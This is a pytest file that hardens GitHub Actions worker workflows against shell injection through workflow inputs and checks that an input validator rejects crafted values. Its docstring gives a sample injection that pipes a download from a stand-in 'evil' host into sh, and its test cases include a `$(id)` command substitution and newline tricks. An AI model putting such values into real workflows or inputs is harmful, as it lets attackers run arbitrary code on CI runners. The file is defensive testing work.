"""Worker workflows must not interpolate inputs into shell commands.

`${{ inputs.x }}` inside a `run:` script is substituted before the shell
runs, so a crafted input (e.g. `x"; curl evil | sh; "`) executes. Inputs go
through `env:` and are referenced as shell variables instead.
"""
from pathlib import Path

import pytest
import yaml

ROOT = Path(__file__).resolve().parents[2]
WORKFLOWS = [
    ROOT / ".github/workflows/repo-maintenance-worker.yml",
    ROOT / "target-repo-template/.github/workflows/matrix-codex-worker.yml",
    ROOT / "matrix_codex/worker_templates/matrix-maintainer.yml",
]


@pytest.mark.parametrize("path", WORKFLOWS, ids=lambda p: p.name)
def test_no_inputs_expression_in_run_scripts(path: Path) -> None:
    doc = yaml.safe_load(path.read_text(encoding="utf-8"))
    for job in doc["jobs"].values():
        for step in job.get("steps", []):
            run = step.get("run", "")
            assert "${{ inputs." not in run and "github.event.inputs" not in run, (path.name, run)


@pytest.mark.parametrize("path", WORKFLOWS[:2], ids=lambda p: p.name)
def test_operation_is_validated_first(path: Path) -> None:
    doc = yaml.safe_load(path.read_text(encoding="utf-8"))
    job = next(iter(doc["jobs"].values()))
    names = [s.get("name") for s in job["steps"]]
    assert names[0] == "Validate inputs" or names[1] == "Validate inputs"
    assert job["env"]["OPERATION"] == "${{ inputs.operation }}"


@pytest.mark.parametrize("path", WORKFLOWS[:2], ids=lambda p: p.name)
@pytest.mark.parametrize("value,ok", [
    ("maintenance", True),
    ("dependency-update", True),
    ("maintenance\nsecond-line", False),   # grep -E accepted this line by line
    ("second\nmaintenance", False),
    ("x\r", False),
    ("a$(id)", False),
    ("", False),
])
def test_operation_validator_matches_whole_value(path: Path, value: str, ok: bool) -> None:
    """Run the workflow's own validation script in bash with OPERATION set."""
    import shutil
    import subprocess

    if not shutil.which("bash"):
        pytest.skip("bash not available")
    doc = yaml.safe_load(path.read_text(encoding="utf-8"))
    job = next(iter(doc["jobs"].values()))
    script = next(s["run"] for s in job["steps"] if s.get("name") == "Validate inputs")
    res = subprocess.run(["bash", "-e", "-c", script], env={"OPERATION": value, "PATH": "/usr/bin:/bin"},
                         capture_output=True, text=True, check=False)
    assert (res.returncode == 0) is ok, (value, res.stdout, res.stderr)
